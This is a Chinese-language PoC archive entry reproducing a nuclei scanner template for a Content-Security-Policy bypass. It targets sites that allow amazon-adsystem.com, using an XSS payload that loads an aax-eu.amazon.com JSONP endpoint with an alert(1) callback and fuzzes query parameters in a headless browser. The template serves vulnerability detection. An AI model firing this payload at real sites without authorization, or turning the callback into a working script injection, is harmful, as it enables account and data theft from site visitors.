---
title: 'amazon-aax-eu-csp-bypass: Content-Security-Policy Bypass - Amazon AAX EU'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Amazon AAX EU
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amazon-aax-eu-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/gRptrhsrohPbt91Rz_U2_ef-opTg2_cjU8OklmpGYjT7TZZa_kjPAGCIDIPVA9CA2Q2v_w5OiZ6hS7oKIKfcOooYkiXRAvhLFh8z2xh4KBGlYnn0W7JpCVnr
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-amazon-aax-eu_26652
---

# amazon-aax-eu-csp-bypass: Content-Security-Policy Bypass - Amazon AAX EU

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gRptrhsrohPbt91Rz_U2_ef-opTg2_cjU8OklmpGYjT7TZZa_kjPAGCIDIPVA9CA2Q2v_w5OiZ6hS7oKIKfcOooYkiXRAvhLFh8z2xh4KBGlYnn0W7JpCVnr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Amazon AAX EU
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: amazon-aax-eu-csp-bypass

info:
  name: Content-Security-Policy Bypass - Amazon AAX EU
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,amazon-aax-eu,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "amazon-adsystem.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: amazon_aax_eu_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://aax-eu.amazon.com/e/xsp/getAdj?callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "amazon_aax_eu_csp_xss == true"
# digest: 490a004630440220111bedcfc4032427f91bce6008bdf6ad79f5d1d932f291d97327d0d95aeb5e57022053e146e9eb1555597d5078dda6425b31fb35363c1804639ae76fcb73117280f8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_amazon-aax-eu-csp-bypass-content-security-policy-bypass-amazon-aax-eu.yaml`](../../pocs/2025/2025_amazon-aax-eu-csp-bypass-content-security-policy-bypass-amazon-aax-eu.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amazon-aax-eu-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-amazon-aax-eu_26652
